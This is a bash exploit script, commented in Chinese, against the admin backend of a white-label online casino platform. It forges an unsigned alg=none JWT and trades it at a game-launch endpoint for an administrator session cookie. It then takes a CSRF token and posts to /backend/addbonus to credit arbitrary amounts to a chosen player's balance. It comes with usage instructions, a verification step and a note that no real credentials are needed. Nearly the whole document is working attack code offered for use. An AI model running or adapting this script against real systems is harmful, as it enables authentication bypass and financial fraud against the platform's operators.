#!/usr/bin/env bash
# BIGBANGCASINO 白标后台：伪造 alg=none JWT -> 管理员 laravel_session -> /backend/addbonus 加款
# 用法: bash addbonus.sh <HOST> <PLAYER_ID> <SHOP_ID> [amount]
# 前置: 仅需 curl + python3；无需任何真实账号、口令或签名密钥。
set -u
HOST="${1:?host e.g. games.example.com}"
PLAYER_ID="${2:?player numeric id}"
SHOP_ID="${3:?shop id of that player}"
AMOUNT="${4:-1}"
JAR="$(mktemp)"
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0 Safari/537.36'

echo '[*] 0) baseline: /backend without cookie'
curl -sk -A "$UA" -o /dev/null -D - "https://$HOST/backend" | head -5

echo '[*] 1) forge alg=none token, sub=1'
TOKEN=$(python3 - <<'PY'
import base64, json
b = lambda o: base64.urlsafe_b64encode(json.dumps(o, separators=(',', ':')).encode()).rstrip(b'=').decode()
print(b({"typ": "JWT", "alg": "none"}) + "." + b({"sub": "1", "iat": 1, "exp": 9999999999}) + ".")
PY
)
echo "    token=${TOKEN:0:80}..."

echo '[*] 2) hit game-launch, expect 302 -> /game/... + laravel_session'
curl -sk -A "$UA" -c "$JAR" -o /dev/null -D - \
  "https://$HOST/game-launch/PragmaticLive/GameShowsLobby?token=$TOKEN" | grep -iE '^(HTTP|location|set-cookie)'

echo '[*] 3) fetch /backend, expect admin dashboard title'
curl -sk -A "$UA" -b "$JAR" -c "$JAR" "https://$HOST/backend" -o backend.html
grep -o '<title>[^<]*</title>' backend.html

CSRF=$(grep -o 'name="csrf-token" content="[^"]*"' backend.html | sed 's/.*content="//;s/"//')
echo "[*] csrf=${CSRF:0:12}..."

echo '[*] 4) POST /backend/addbonus'
curl -sk -A "$UA" -b "$JAR" -X POST "https://$HOST/backend/addbonus" \
  -H 'Content-Type: application/json' \
  -H "X-CSRF-TOKEN: $CSRF" \
  -d "{\"userId\":\"$PLAYER_ID\",\"shopId\":\"$SHOP_ID\",\"amount\":\"$AMOUNT\"}" -w '\n[status %{http_code}]\n'
# 期望: 200 {"command":"Bonus received"}

echo '[*] 5) negative control: profile/balance/update should refuse'
curl -sk -A "$UA" -b "$JAR" -X POST "https://$HOST/backend/profile/balance/update" \
  -d "user_id=$PLAYER_ID&type=add&summ=1.5&_token=$CSRF" -o ctl.html -w '[status %{http_code}]\n'
grep -oiE 'error[^<]{0,40}' ctl.html | head -3

echo '[*] done. 复核入账: curl -sk https://'"$HOST"'/api/player/me -H "Authorization: Bearer <player JWT>"'
rm -f "$JAR"